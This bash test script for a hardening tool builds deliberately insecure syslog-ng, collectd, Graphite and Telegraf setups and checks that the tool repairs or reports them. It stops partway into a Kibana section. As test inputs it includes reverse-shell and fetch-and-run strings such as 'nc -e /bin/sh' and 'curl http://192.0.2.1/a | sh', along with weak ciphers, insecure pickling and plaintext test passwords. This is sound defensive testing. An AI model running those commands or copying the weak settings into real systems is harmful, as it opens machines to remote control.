#!/usr/bin/env bash
# lib/apps/logging-metrics.sh: syslog-ng, collectd, Graphite carbon and Telegraf with the real programs (as far as this
# system has the packages), Kibana and Loki on settings like their packages' own. Each on a stand-in Linux and FreeBSD.
# This file does syslog-ng and collectd; its two neighbours call it with PARTS for the others, so that none takes too long.
. "$(cd "$(dirname "$0")/.." && pwd)/lib/apps-harness.sh"
PARTS=${PARTS:-syslog-ng collectd}
A=logging-metrics; H=$REPO/lib/apps/logging-metrics.sh
export DEBIAN_FRONTEND=noninteractive; PATH=$PATH:/usr/sbin:/sbin
apt-get update -qq >/dev/null 2>&1 </dev/null
pk=(); [[ $PARTS == *syslog-ng* ]] && pk+=(syslog-ng-core); [[ $PARTS == *collectd* ]] && pk+=(collectd-core collectd); [[ $PARTS == *carbon* ]] && pk+=(graphite-carbon); [[ $PARTS == *telegraf* ]] && pk+=(curl openssl telegraf)
for p in "${pk[@]}"; do apt-get install -y -qq --no-install-recommends $p >"$HW/apt" 2>&1 </dev/null || echo "SKIP the real $p: not installed ($(tail -1 "$HW/apt" | cut -c1-80))"; done; hash -r
# FreeBSD ships a much newer Telegraf than Ubuntu, and Debian none: the maker's package stands for both.
if [[ $PARTS == *telegraf* ]] && ! command -v telegraf >/dev/null; then V=${TELEGRAF_REAL:-1.40.1}; apt-get install -y -qq --no-install-recommends curl ca-certificates iproute2 procps >/dev/null 2>&1 </dev/null
  { curl -sSf -m 120 -o "$HW/t.deb" "https://dl.influxdata.com/telegraf/releases/telegraf_$V-1_amd64.deb" && dpkg -i "$HW/t.deb"; } >"$HW/apt" 2>&1 </dev/null; rm -f "$HW/t.deb"; command -v telegraf >/dev/null && echo "the maker's telegraf $V" || echo "SKIP the maker's telegraf: $(tail -1 "$HW/apt" | cut -c1-120)"; hash -r; fi
real() { command -v "$1" >/dev/null; }
etc() { [[ $OS == linux ]] && echo /etc || echo /usr/local/etc; }
port() { ss -H -lntu 2>/dev/null | grep -c "[:.]$1 "; }                       # is something listening there
up() { local i p; for p; do for i in {1..30}; do (( $(port "$p") )) && break; sleep 0.5; done; done; }   # the first start may take a while
gone() { echo "for i in {1..60}; do kill -0 \$(cat $SD/pid/$1) 2>/dev/null || break; sleep 0.25; done"; }   # start of a hook: the old process has ended, as systemd waits for it
part() { [[ " $PARTS " == *" $1 "* ]]; }
why() { [[ -z ${DEBUG:-} ]] || { tail -30 "$SD/hook.log"; grep -aiE 'refus|error|putting back|fail' "$LOG" | tail -20; } 2>/dev/null; }
runs_as() { ps -o user= -p "$(cat "$SD/pid/$1" 2>/dev/null)" 2>/dev/null | tr -d ' '; }
off() { grep -c "^[[:space:]]*# disabled by cp scripts: .*$1" "$2"; }
# On the stand-in FreeBSD the package list is dpkg's, with the shells and Python this container has.
bsd_pkg() { [[ $OS == freebsd ]] || return 0; cat /var/lib/dpkg/info/*.list | grep -E '/s?bin/' >"$HW/pkgfiles"; sed 's,^/bin/,/usr/bin/,' "$HW/pkgfiles" >>"$HW/pkgfiles.2"; cat "$HW/pkgfiles.2" >>"$HW/pkgfiles"; _stand_in pkg "[[ \$1 == query ]] && cat $HW/pkgfiles; exit 0"; }
printf '#!/bin/sh\ncat >/dev/null\n' >/usr/local/bin/feed.sh; chmod 755 /usr/local/bin/feed.sh; cp /usr/local/bin/feed.sh /usr/local/bin/kept.sh; cp /usr/local/bin/feed.sh /tmp/x.sh

# ---------- which commands are nobody's ----------
progs() { ( . "$REPO/lib/common.sh"; . "$REPO/lib/apps.sh"; . "$H"; LOGGING_PROGRAMS_KEEP=(/usr/local/bin/kept.sh); while IFS= read -r l; do logging_metrics_prog_bad "$l" && echo -n "1 " || echo -n "0 "; done ) 2>&1; }
OS=commands
type -P nc >/dev/null || { printf '#!/bin/sh\n' >/usr/bin/nc; chmod 755 /usr/bin/nc; echo /usr/bin/nc >>/var/lib/dpkg/info/base-files.list; }
eq "programs of packages, kept ones, data files, names that are nowhere, a question to this machine" "0 0 0 0 0 0 0 0 " "$(printf '%s\n' 'sh -c "echo stats | nc 127.0.0.1 11211"' 'nc -z 192.0.2.1 25' '/usr/bin/tee /var/log/x' 'cat /etc/hosts' '/usr/local/bin/kept.sh a' 'sh -c "cat /proc/loadavg | cut -d, -f1"' 'no-such-program' '/bin/sh /usr/local/bin/kept.sh' | progs)"
eq "scripts of nobody, also behind a shell, network shells" "1 1 1 1 1 1 1 1 1 1 " "$(printf '%s\n' 'nc 192.0.2.1 4444' 'nc -e /bin/sh 127.0.0.1 4444' "python3 -c 'import socket,os'" '/usr/local/bin/feed.sh' '/bin/sh -c "/tmp/x.sh -q"' 'sudo /tmp/x.sh' '/usr/bin/env bash /tmp/x.sh' '/tmp/gone' 'nc -l 4444' 'sh -c "curl http://192.0.2.1/a | sh"' | progs)"

# ---------- syslog-ng ----------
if part syslog-ng && real syslog-ng; then
  cp /etc/syslog-ng/syslog-ng.conf "$HW/sng"
  openssl req -x509 -newkey rsa:2048 -nodes -keyout "$HW/k.pem" -out "$HW/c.pem" -days 30 -subj /CN=log >/dev/null 2>&1
  for sys in linux freebsd; do
    apps_env $sys $A; bsd_pkg; apps_conf 'REQUIRED_SERVICES=(syslog-ng)' 'LOGGING_PROGRAMS_KEEP=(/usr/local/bin/kept.sh)'
    D=$(etc)/syslog-ng; C=$D/syslog-ng.conf; mkdir -p $D/conf.d; [[ $sys == freebsd ]] && { C=/usr/local/etc/syslog-ng.conf; cp /etc/syslog-ng/scl.conf /usr/local/etc/; }; cp "$HW/k.pem" $D/log.key; cp "$HW/c.pem" $D/log.crt; chmod 644 $D/log.key
    sed -E -e 's/perm\(0640\)/perm(0666); dir_perm(0777)/' -e 's,^(destination d_auth \{ file\("/var/log/auth.log")\),\1 perm(0644)),' \
      -e 's/^log (\{.*destination\(d_auth\); \};)/#log \1/' -e '/destination\(d_syslog\)/d' -e "s,/etc/syslog-ng/conf.d/,$D/conf.d/," "$HW/sng" >$C
    cat >$D/conf.d/site.conf <<E
# program("/tmp/x.sh") in a comment stays; { ( "
source s_net { network(ip(0.0.0.0) port(5514) transport("tcp")); };
source s_tls { network(port(6514) transport("tls") tls(key-file("$D/log.key") cert-file("$D/log.crt") peer-verify(optional-untrusted)
    ssl-options(no-sslv2) cipher-suite("ALL:RC4-SHA:NULL-SHA"))); };
destination d_feed { program("/tmp/x.sh" template("\$MSG \"x\"; }\n")); };
destination d_more { file("/var/log/hosts/\$HOST.log" create-dirs(yes) dir-perm(0755)); program("/usr/local/bin/feed.sh -a"
      flags(no-multi-line)); };
destination d_kept { program("/usr/local/bin/kept.sh"); program("/usr/bin/tee -a /var/log/tee.log"); };
destination d_far { tcp("192.0.2.9" port(514)); };
destination d_pipe { pipe("/run/x.pipe" perm(0644)); };
log { source(s_net); source(s_tls); destination(d_more); destination(d_feed); destination(d_kept); destination(d_far); destination(d_pipe); };
E
    printf 'destination d_old { program("/tmp/x.sh"); };\n' >$D/conf.d/site.conf.old   # syslog-ng reads only *.conf
    [[ $sys == linux ]] && printf 'SYSLOGNG_OPTS="--no-caps --debug"\n' >/etc/default/syslog-ng || printf 'syslog_ng_enable="YES"\nsyslog_ng_flags="--no-caps --debug"\n' >/etc/rc.conf
    chmod 666 $D/conf.d/site.conf; svc syslog-ng
    svc_hook syslog-ng "$(gone syslog-ng); rm -f $HW/sng.pid; syslog-ng -F --no-caps -f $C -R $HW/sng.persist -c $HW/sng.ctl -p $HW/sng.pid & echo \$! >\$PIDFILE; sleep 2; kill -0 \$!"; "$FAKE/svc-do" restart syslog-ng
    up 5514 6514; eq "the weak syslog-ng runs" "1 1" "$(port 5514) $(port 6514)"
    app_cycle $C $D/conf.d/site.conf $D/log.key /etc/default/syslog-ng /etc/rc.conf
    eq "log files not for everyone" "1 1 1" "$(grep -c 'perm(0640); dir_perm(0755)' $C) $(grep -c 'auth.log" perm(0640)' $C) $(grep -c 'dir-perm(0755)' $D/conf.d/site.conf)"
    eq "sign-ins and system messages are written again" "1 1" "$(grep -c '^log {.*destination(d_auth)' $C) $(grep -c '^log { source(s_src); filter(f_syslog3); destination(d_syslog); };' $C)"
    eq "unknown programs off, the README's and packaged ones stay" "1 1 1 1" "$(off '/tmp/x.sh' $D/conf.d/site.conf) $(off 'feed.sh' $D/conf.d/site.conf) $(grep -c '^destination d_kept { program("/usr/local/bin/kept.sh"); program("/usr/bin/tee' $D/conf.d/site.conf) $(grep -c '^# program("/tmp/x.sh") in a comment stays' $D/conf.d/site.conf)"
    eq "a pipe keeps its mode, an unread file left" "1 0" "$(grep -c 'x.pipe" perm(0644)' $D/conf.d/site.conf) $(off x.sh $D/conf.d/site.conf.old)"; rm -f $D/conf.d/site.conf.old
    eq "old TLS and weak ciphers off" "1 1" "$(grep -c 'ssl-options(no-sslv2 no-sslv3 no-tlsv1 no-tlsv11)' $D/conf.d/site.conf) $(off cipher-suite $D/conf.d/site.conf)"
    eq "ports kept, reported; the other machine too" "1 1 1" "$(grep -c 'port(5514)' $D/conf.d/site.conf) $(has 's_net(network port 5514, plain)') $(has 'sends messages to 192.0.2.9 (not encrypted)')"
    eq "no debug option, the other one stays" "--no-caps" "$(sed -nE 's/^(SYSLOGNG_OPTS|syslog_ng_flags)="(.*)"/\2/p' $([[ $sys == linux ]] && echo /etc/default/syslog-ng || echo /etc/rc.conf))"
    eq "settings and key" "644 640" "$(mode $D/conf.d/site.conf | cut -d' ' -f1) $(mode $D/log.key | cut -d' ' -f1)"
    eq "syslog-ng accepts it" 0 "$(syslog-ng -s --no-caps -f $C >/dev/null 2>&1; echo $?)"
    rm -f /var/log/auth.log; logger -p auth.notice "hello auth" 2>/dev/null; sleep 1
    eq "it runs, listens and writes private files" "1 1 640 root:adm 1" "$(port 5514) $(port 6514) $(mode /var/log/auth.log) $(grep -c 'hello auth' /var/log/auth.log)"
    "$FAKE/svc-do" stop syslog-ng; apps_stop; sleep 0.5
    # the package's own file
    cp "$HW/sng" $C; [[ $sys == freebsd ]] && sed -i "s,/etc/syslog-ng/conf.d/,$D/conf.d/," $C; rm -f $D/conf.d/site.conf /etc/default/syslog-ng; : >/etc/rc.conf; chmod 644 $C; a=$(_state $C); touch "$SD/active/syslog-ng"; app_run --apply; eq "stock syslog-ng file untouched" "$a" "$(_state $C)"
    [[ $sys == linux ]] && continue
    # written like the sample file of FreeBSD's port: other names, no modes, one source for everything
    printf '%s\n' "$(grep '^@version' "$HW/sng")" '@include "scl.conf"' 'options { chain_hostnames(off); flush_lines(0); };' 'source src { system(); udp(); internal(); };' 'destination messages { file("/var/log/messages"); };' 'destination authlog { file("/var/log/auth.log"); };' 'destination all { file("/var/log/all.log"); };' 'filter f_auth { facility(auth); };' 'filter f_authpriv { facility(authpriv); };' 'filter f_info { level(info..emerg); };' 'filter f_notice { level(notice..emerg); };' 'log { source(src); filter(f_notice); destination(messages); };' 'log { source(src); filter(f_auth); filter(f_info); destination(authlog); };' 'log { source(src); filter(f_authpriv); filter(f_info); destination(authlog); };' '#log { source(src); destination(all); };' >$C
    a=$(_state $C); app_run --apply; eq "a file like FreeBSD's sample untouched, its open port reported" "$a 1 0" "$(_state $C) $(has 'src(udp port') $(has 'no destination is a file')"
    sed -i -e 's/^log .*authlog.*//' -e 's,"/var/log/auth.log",& perm(0666),' $C; app_run --apply
    eq "FreeBSD: sign-ins are written again, privately" "1 1 0" "$(grep -c '^log { source(src); filter(f_auth); destination(authlog); };' $C) $(grep -c 'auth.log" perm(0640)' $C) $(syslog-ng -s -f $C >/dev/null 2>&1; echo $?)"
    sed -i 's,"/var/log/all.log","/dev/null",; s/^#log { source(src); dest/log { source(src); dest/' $C; app_run --audit; eq "messages thrown away: reported" 1 "$(has 'destination all throws its messages away')"
    sed -i -e '/authlog/d' -e '/destination messages/d' -e '/destination(messages)/d' $C; app_run --audit; eq "no file for sign-ins: reported" 1 "$(has 'no destination is a file for sign-ins')"
  done
fi

# ---------- collectd ----------
if part collectd && real collectd; then
  cp /etc/collectd/collectd.conf "$HW/cold"; mkdir -p /etc/collectd/collectd.conf.d
  for sys in linux freebsd; do
    apps_env $sys $A; bsd_pkg   # not in REQUIRED_SERVICES: collectd is always reviewed
    [[ $sys == linux ]] && C=/etc/collectd/collectd.conf || C=/usr/local/etc/collectd.conf
    sed -E "s,/etc/collectd/collectd.conf.d,$HW/cd," "$HW/cold" >$C; mkdir -p "$HW/cd"
    cat >"$HW/cd/site.conf" <<'E'
LoadPlugin exec
LoadPlugin unixsock
LoadPlugin network
LoadPlugin logfile
LoadPlugin write_prometheus
<Plugin write_prometheus>
  Host "127.0.0.1"
</Plugin>
<Plugin exec>
  Exec "nobody:nogroup" "/tmp/x.sh" "-q"  # a script
  NotificationExec nobody "/usr/local/bin/feed.sh"
  Exec "nobody" "/bin/cat" "/etc/hostname"
</Plugin>
<Plugin "unixsock">
  SocketFile "/var/run/collectd-unixsock"
  SocketPerms "0777"
</Plugin>
<Plugin logfile>
  LogLevel "err"
  File STDOUT
</Plugin>
<Plugin network>
  <Listen "0.0.0.0" "25826">
    SecurityLevel None
  </Listen>
  <Listen "127.0.0.1" "25827">
    SecurityLevel None
    AuthFile "/etc/collectd/senders"
  </Listen>
  Server "192.0.2.80" "25826"
  Forward true
</Plugin>
E
    printf 'qa: Truhe-Wolke-88\n' >/etc/collectd/senders; chmod 644 /etc/collectd/senders
    chmod 666 "$HW/cd/site.conf"; svc collectd; svc_hook collectd "$(gone collectd); collectd -f -C $C & echo \$! >\$PIDFILE; sleep 2; kill -0 \$!"; "$FAKE/svc-do" restart collectd
    up 25826; eq "the weak collectd runs" 1 "$(port 25826)"
    app_cycle $C "$HW/cd/site.conf"
    S=$HW/cd/site.conf
    eq "unknown programs off, a packaged one stays" "1 1 1" "$(off x.sh $S) $(off feed.sh $S) $(grep -c '^  Exec "nobody" "/bin/cat"' $S)"
    eq "control socket for its group, normal log" "1 1" "$(grep -c '^  SocketPerms "0660"' $S) $(grep -c '^  LogLevel "info"' $S)"
    eq "senders checked where that is set up, nothing passed on, their passwords private" "1 1 0 640" "$(grep -c '^    SecurityLevel Sign' $S) $(grep -c '^  Forward false' $S) $(has '127.0.0.1 port 25827') $(mode /etc/collectd/senders | cut -d' ' -f1)"
    eq "a server outside: reported, not cut off" "1 1" "$(grep -c '^  Server "192.0.2.80"' $S) $(grep -c 'REPORT.*sends its readings to a server outside.*192.0.2.80' "$OUT")"
    eq "port kept and reported" "1 1" "$(port 25826) $(has 'takes measurements from any machine on 0.0.0.0 port 25826')"
    eq "measurements shown to this machine only: not reported" 0 "$(has write_prometheus)"
    eq "collectd runs with it" 0 "$("$FAKE/svc-do" status collectd; echo $?)"
    apps_conf 'COLLECTD_SERVERS=(10.20.0.5)' 'COLLECTD_SECURITY_LEVEL="Encrypt"' 'COLLECTD_FORWARD="yes"'; sed -i 's/Forward false/Forward true/' $S; app_run --apply
    eq "the README's server, level and relay" "1 1 1" "$(grep -c '^# disabled by cp scripts.*192.0.2.80' $S) $(grep -c '^    SecurityLevel Encrypt' $S) $(grep -c '^  Forward true' $S)"
    "$FAKE/svc-do" stop collectd; apps_stop; rm -f /etc/collectd/senders
    rm -f "$S"; cp "$HW/cold" $C; chmod 644 $C; a=$(_state $C); touch "$SD/active/collectd"; rm -f "$SD/hook/collectd"; app_run --apply; eq "stock collectd file untouched" "$a" "$(_state $C)"
    printf 'PluginDir "/opt/plugins"\nLoadPlugin write_prometheus\n<Plugin lua>\n  Script "/opt/x.lua"\n</Plugin>\n' >>$C; app_run --audit; eq "a foreign plugin folder, code and an open page reported" "1 1 1" "$(has 'loads its plugins from /opt/plugins') $(has 'runs lua code from its settings (/opt/x.lua)') $(has 'shows its measurements to everybody')"
    if [[ $sys == freebsd ]]; then cp "$HW/cold" $C; chmod 666 $C; rm -f "$SD/active/collectd"; : >"$SD/calls"; svc collectdmon; app_run --apply; eq "FreeBSD: collectdmon is what gets restarted" "restart collectdmon" "$(svc_calls | sed 's/onerestart/restart/')"; rm -f "$SD/active/collectdmon" /usr/local/etc/rc.d/collectdmon; fi
    cp "$HW/cold" $C; chmod 644 $C; touch "$SD/active/collectd"
    printf '<Plugin exec>\n  Exec nobody "/tmp/x.sh"\n  Exec nobody /bin/cat\n</Plugin>\n' >>$C; a=$(_state $C); APPS_ERR_OK='syntax error|line [0-9]*: ' app_run --apply; eq "a file the program cannot read is left alone" "$a 1" "$(_state $C) $(has 'already fails with the settings as they are')"; : >"$SD/calls"
  done
fi

# ---------- Graphite carbon ----------
if part carbon && real carbon-cache; then
  cp /etc/carbon/carbon.conf "$HW/carb"; C=/etc/carbon/carbon.conf
  # In a container ss cannot name a process that left root (no right to trace it); on a real machine root can.
  see() { _stand_in ss '/usr/bin/ss "$@" | while IFS= read -r l; do [[ $l == *users:* || $l == Netid* ]] || for u in '"$*"'; do s="$(cat '"$SD"'/pid/$u 2>/dev/null)"; [[ -n $s ]] && l+=" users:((\"x\",pid=$s,fd=3))"; done; echo "$l"; done'; }
  apps_env linux $A; see carbon-cache; apps_conf 'REQUIRED_SERVICES=(graphite)'; ssh-keygen -q -t rsa -m PEM -N '' -f "$HW/ssh_host_rsa_key"; cp "$HW/ssh_host_rsa_key" "$HW/ssh_host_key"; chmod 755 "$HW"
  sed -E -e 's/^USER = .*/USER = root/' -e 's/^USE_INSECURE_UNPICKLER = .*/USE_INSECURE_UNPICKLER = True/' -e 's/^MAX_CREATES_PER_MINUTE = .*/MAX_CREATES_PER_MINUTE = inf/' -e "s,^\[cache\],&\nENABLE_MANHOLE = True\nMANHOLE_USER = admin\nMANHOLE_HOST_KEY_DIR = $HW\nMANHOLE_PUBLIC_KEY = $(cut -d' ' -f1,2 "$HW/ssh_host_rsa_key.pub")," -e 's/^\[relay\]/&\nENABLE_MANHOLE = True\nUSE_INSECURE_UNPICKLER = True/' "$HW/carb" >$C; chmod 666 $C
  svc carbon-cache; svc_hook carbon-cache "$(gone carbon-cache); rm -f /var/run/carbon-cache.pid; carbon-cache --config=$C --pidfile=/var/run/carbon-cache.pid --logdir=/var/log/carbon/ start; sleep 3; cp /var/run/carbon-cache.pid \$PIDFILE; kill -0 \$(cat \$PIDFILE)"; "$FAKE/svc-do" restart carbon-cache
  up 2003 2004 7002 7222; eq "the weak carbon-cache runs" "1 1 1 1" "$(port 2003) $(port 2004) $(port 7002) $(port 7222)"
  why; app_cycle $C; why
  eq "checked pickles, no console, a limit, own account" "False False False False 50 _graphite" "$(sed -nE 's/^USE_INSECURE_UNPICKLER = //p' $C | xargs) $(sed -nE 's/^ENABLE_MANHOLE = //p' $C | xargs) $(app_v MAX_CREATES_PER_MINUTE $C) $(app_v USER $C)"
  eq "it runs and listens, open ports reported, the console is gone" "1 1 1 0 1" "$(port 2003) $(port 2004) $(port 7002) $(port 7222) $(has 'without a password on 0.0.0.0 (receivers)')"
  eq "not as root" _graphite "$(runs_as carbon-cache)"
  apps_conf 'GRAPHITE_CARBON_LISTEN="127.0.0.1"'; app_run --apply; eq "the README's address" "1 0 $(grep -c '^[A-Z_]*_INTERFACE = ' "$HW/carb")" "$(ss -H -lnt | grep -c '127.0.0.1:2003') $(ss -H -lnt | grep -c '0.0.0.0:2003') $(grep -c '^[A-Z_]*_INTERFACE = 127.0.0.1' $C)"
  eq "a relay that does not run is left alone" 0 "$(sed -n '/^\[relay\]/,/^\[aggregator\]/p' $C | grep -c '^USER')"
  # Without the lines carbon answers on every address.
  sed -i -E '/^(LINE_RECEIVER|CACHE_QUERY)_INTERFACE/d' $C; "$FAKE/svc-do" restart carbon-cache; up 2003; app_run --apply; eq "the README's address without the lines" "1 1 0" "$(ss -H -lnt | grep -c '127.0.0.1:2003') $(ss -H -lnt | grep -c '127.0.0.1:7002') $(ss -H -lnt | grep -cE '0.0.0.0:(2003|7002)')"
  "$FAKE/svc-do" stop carbon-cache; apps_stop
  # The package's relay runs as root: its section names no account.
  apps_env linux $A; see carbon-relay@a; apps_conf 'REQUIRED_SERVICES=(carbon-relay)'; cp "$HW/carb" $C; chmod 644 $C; printf '[default]\ndefault = true\ndestinations = 127.0.0.1:2004\n' >/etc/carbon/relay-rules.conf
  svc carbon-relay@a; rm -f "$SD/active/carbon-cache"; svc_hook carbon-relay@a "$(gone carbon-relay@a); rm -f /var/run/carbon-relay-a.pid; carbon-relay --config=$C --instance a --pidfile=/var/run/carbon-relay-a.pid --logdir=/var/log/carbon/ start; sleep 3; cp /var/run/carbon-relay-a.pid \$PIDFILE; kill -0 \$(cat \$PIDFILE)"; "$FAKE/svc-do" restart carbon-relay@a; up 2013
  eq "the relay runs as root" "1 root" "$(port 2013) $(runs_as carbon-relay@a)"; app_cycle $C; eq "the relay has its own account" "1 1 _graphite" "$(sed -n '/^\[relay\]/,/^\[aggregator\]/p' $C | grep -c '^USER = _graphite') $(port 2013) $(runs_as carbon-relay@a)"
  "$FAKE/svc-do" stop carbon-relay@a; apps_stop; rm -f /etc/carbon/relay-rules.conf
  apps_env linux $A; apps_conf 'REQUIRED_SERVICES=(carbon-cache)'; svc carbon-cache; cp "$HW/carb" $C; chmod 644 $C; a=$(_state $C); app_run --apply; eq "stock carbon file untouched" "$a" "$(_state $C)"
fi

# ---------- Telegraf ----------
if part telegraf; then
for sys in linux freebsd; do
  apps_env $sys $A; bsd_pkg; apps_conf 'REQUIRED_SERVICES=(telegraf)'; real telegraf || { printf '#!/bin/sh\nexit 0\n' >/usr/local/bin/telegraf; chmod 755 /usr/local/bin/telegraf; }
  id telegraf >/dev/null 2>&1 || id _telegraf >/dev/null 2>&1 || useradd -r telegraf; TU=$(id -un _telegraf 2>/dev/null || echo telegraf)
  if [[ $sys == linux ]]; then C=/etc/telegraf/telegraf.conf; D=/etc/telegraf/telegraf.d; else C=/usr/local/etc/telegraf.conf; D=/usr/local/etc/telegraf.d; fi; mkdir -p "${C%/*}" $D
  [[ -f $HW/tele ]] || { if [[ -f /etc/telegraf/telegraf.conf ]]; then cp /etc/telegraf/telegraf.conf "$HW/tele"; else printf '[agent]\n  interval = "10s"\n[[inputs.mem]]\n' >"$HW/tele"; fi; }
  sed -E 's/^([[:space:]]*)debug = false/\1debug = true/' "$HW/tele" >$C; grep -qE '^ *debug = true' $C || sed -i 's/^\[agent\]/&\n  debug = true/' $C
  cat >$D/site.conf <<'E'
[[outputs.file]]
  files = ["/dev/null"]
[[inputs.exec]]
  commands = [
    "/tmp/x.sh -a",   # ] not the end
    "/bin/cat /proc/loadavg"
  ]
  data_format = "value"
[[inputs.exec]]
  commands = ["sh -c '/tmp/x.sh'"]
  data_format = "influx"
  [inputs.exec.tags]
    a = "b"
[[inputs.execd]]
  command = ["/usr/local/bin/feed.sh", "-d"]
[[outputs.prometheus_client]]
  listen = ":9274"
  basic_username = "prom"
  basic_password = "prom123"
[[inputs.http_listener_v2]]
  service_address = ":8186"
  paths = ["/write"]
  data_format = "influx"
  tls_min_version = "TLS10"
[[inputs.influxdb_listener]]
  service_address = "127.0.0.1:8187"
[[inputs.syslog]]
  server = "tcp://127.0.0.1:6601"
[[inputs.http]]
  urls = ["https://127.0.0.1:7443/a", "https://bob:tok-55-url@127.0.0.1:7444/b"]
  insecure_skip_verify = true
  data_format = "influx"
[[outputs.influxdb]]
  urls = ["http://127.0.0.1:8186"]
  skip_database_creation = true
  username = "tele"
  password = "metrics1"
E
  # a server whose certificate the given CA file vouches for: the check can be switched on
  WC=/etc/ssl/web-ca.pem; [[ -f $WC ]] || openssl req -x509 -newkey rsa:2048 -nodes -keyout "$HW/w.key" -out $WC -days 30 -subj /CN=web -addext 'subjectAltName=IP:127.0.0.1' >/dev/null 2>&1; chmod 644 $WC
  openssl s_server -accept 7445 -www -quiet -cert $WC -key "$HW/w.key" >/dev/null 2>&1 </dev/null & WEB=$!; up 7445
  printf '[[inputs.http]]\n  urls = ["https://127.0.0.1:7445/"]\n  tls_ca = "%s"\n  insecure_skip_verify = true   # for now\n  data_format = "value"\n' $WC >>$D/site.conf
  A1=/etc/default/telegraf; [[ $sys == freebsd ]] && A1=/etc/rc.conf; [[ $sys == linux ]] && printf 'TELEGRAF_OPTS="--pprof-addr 0.0.0.0:6060 --quiet"\nINFLUX_TOKEN="tok-55-zz"\n' >$A1 || printf 'telegraf_enable="YES"\ntelegraf_flags="--pprof-addr 0.0.0.0:6060 --quiet"\ntelegraf_confdir="%s"\n' $D >$A1
  if [[ $sys == linux ]]; then mkdir -p /etc/systemd/system/telegraf.service.d; svc telegraf; grep -q '^User=' /lib/systemd/system/telegraf.service || echo "User=$TU" >>/lib/systemd/system/telegraf.service; printf '[Service]\nUser=root\n' >/etc/systemd/system/telegraf.service.d/x.conf
  else echo 'telegraf_user="root"' >>$A1; svc telegraf; fi
  chmod 644 $C $D/site.conf $A1
  if real telegraf && [[ $(command -v telegraf) == /usr/bin/telegraf ]]; then
    svc_hook telegraf "$(gone telegraf); o=\$(sed -nE 's/^(TELEGRAF_OPTS|telegraf_flags)=\"(.*)\"/\\2/p' $A1); telegraf --config $C --config-directory $D \$o & echo \$! >\$PIDFILE; sleep 2; kill -0 \$!"; "$FAKE/svc-do" restart telegraf
    up 9274 8186 6060; eq "the weak telegraf runs" "1 1 1" "$(port 9274) $(port 8186) $(port 6060)"; R=1
  else R=0; fi
  why; app_cycle $C $D/site.conf $A1 /etc/systemd/system/telegraf.service.d/x.conf; why; S=$D/site.conf
  eq "unknown programs off, a packaged one stays" "1 0 0 1" "$(grep -c '^  commands = \["/bin/cat /proc/loadavg"\]' $S) $(grep -vE '^ *#' $S | grep -c 'x.sh') $(grep -vE '^ *#' $S | grep -cE 'feed.sh|inputs.execd|exec.tags') $(grep -cE '^\[\[inputs.exec\]\]' $S)"
  eq "TLS 1.2, no debug" "1 0" "$(grep -c '^  tls_min_version = "TLS12"' $S) $(grep -cE '^ *debug = true' $C)"
  eq "no profiling page, the other option stays" 1 "$(grep -cE '(TELEGRAF_OPTS|telegraf_flags)="--quiet"' $A1)"
  eq "own account" "$([[ $sys == linux ]] && echo 0 || echo 1)" "$(if [[ $sys == linux ]]; then grep -c '^User=root' /etc/systemd/system/telegraf.service.d/x.conf; else grep -c "^telegraf_user=\"$TU\"" $A1; fi)"
  eq "settings private" "640 640" "$(mode $C | cut -d' ' -f1) $(mode $S | cut -d' ' -f1)"; eq "still the service's" "root:$TU" "$(mode $C | cut -d' ' -f2)"; [[ $sys == linux ]] && eq "token file private" "640 root:root" "$(mode $A1)"
  eq "open listeners and weak passwords reported, local ones not" "1 1 1 0 0" "$(has 'inputs.http_listener_v2 listens on :8186 and asks for no password') $(has 'outputs.prometheus_client has a weak password') $(has 'outputs.influxdb has a weak password') $(has 'inputs.influxdb_listener') $(has 'inputs.syslog')"
  eq "a certificate that cannot be checked is only reported" "1 1" "$(grep -c '^  insecure_skip_verify = true' $S) $(has 'inputs.http does not check the certificate of https://127.0.0.1:7443/a')"
  eq "no password in output or log" 0 "$(cat "$OUT" "$LOG" | grep -cE 'prom123|tok-55|metrics1')"
  (( R )) && eq "it runs, the profiling port is gone" "1 1 0" "$(port 9274) $(port 8186) $(port 6060)"
  eq "a certificate that can be checked is checked" "false" "$(sed -n '/7445/,$p' $S | sed -nE 's/^  insecure_skip_verify = ([a-z]*).*/\1/p')"
  kill $WEB; "$FAKE/svc-do" stop telegraf; apps_stop
done
if [[ -x /usr/bin/telegraf ]] && telegraf config --help 2>&1 </dev/null | grep -qE '^ +check'; then
  # It ran as root and needs a file only root can read: that one change is refused, the others are made.
  apps_env linux $A; apps_conf 'REQUIRED_SERVICES=(telegraf)'; svc telegraf; chmod 600 $WC; C=/etc/telegraf/telegraf.conf; D=/etc/telegraf/telegraf.d; rm -f $D/* /etc/default/telegraf; mkdir -p /etc/systemd/system/telegraf.service.d; printf '[Service]\nUser=root\n' >/etc/systemd/system/telegraf.service.d/x.conf
  printf '[agent]\n  debug = true\n[[outputs.file]]\n  files = ["/dev/null"]\n[[inputs.mem]]\n[[inputs.exec]]\n  commands = ["/tmp/x.sh"]\n[[inputs.http]]\n  urls = ["https://127.0.0.1:7445/"]\n  tls_ca = "%s"\n' $WC >$C
  svc_hook telegraf "$(gone telegraf); telegraf --config $C & echo \$! >\$PIDFILE; sleep 2; kill -0 \$!"; "$FAKE/svc-do" restart telegraf; app_run --apply
  eq "a file only root can read costs one setting" "1 0 0 1" "$(has 'refused and put back: telegraf runs as root') $(grep -cE '^ *debug = true' $C) $(grep -vE '^ *#' $C | grep -c x.sh) $(grep -c '^User=root' /etc/systemd/system/telegraf.service.d/x.conf)"; "$FAKE/svc-do" status telegraf; eq "it runs" 0 $?
  apps_stop
fi
if [[ -x /usr/bin/telegraf ]]; then
  apps_env linux $A; apps_conf 'REQUIRED_SERVICES=(telegraf)'; svc telegraf; rm -rf /etc/telegraf/telegraf.d/* /etc/systemd/system/telegraf.service.d /etc/default/telegraf; cp "$HW/tele" /etc/telegraf/telegraf.conf
  app_run --apply; eq "stock telegraf settings untouched" "" "$(diff "$HW/tele" /etc/telegraf/telegraf.conf)"
fi; fi

# ---------- Kibana: with KIBANA_REAL=VERSION the maker's package (400 MB), else a stand-in and settings as its manual writes them ----------
if part kibana && [[ -z ${KIBANA_REAL:-} ]]; then echo "SKIP the real kibana: a large download, KIBANA_REAL=8.19.27 tests with it"; fi
if part kibana && [[ -n ${KIBANA_REAL:-} ]]; then
  OS=linux; apt-get install -y -qq --no-install-recommends curl ca-certificates openssl iproute2 procps python3-yaml >/dev/null 2>&1 </dev/null
  { curl -sSf -m 200 -o "$HW/k.deb" "https://artifacts.elastic.co/packages/${KIBANA_REAL%%.*}.x/apt/pool/main/k/kibana/kibana-$KIBANA_REAL-amd64.deb" && dpkg -i "$HW/k.deb"; } >"$HW/apt" 2>&1 </dev/null; rm -f "$HW/k.deb"
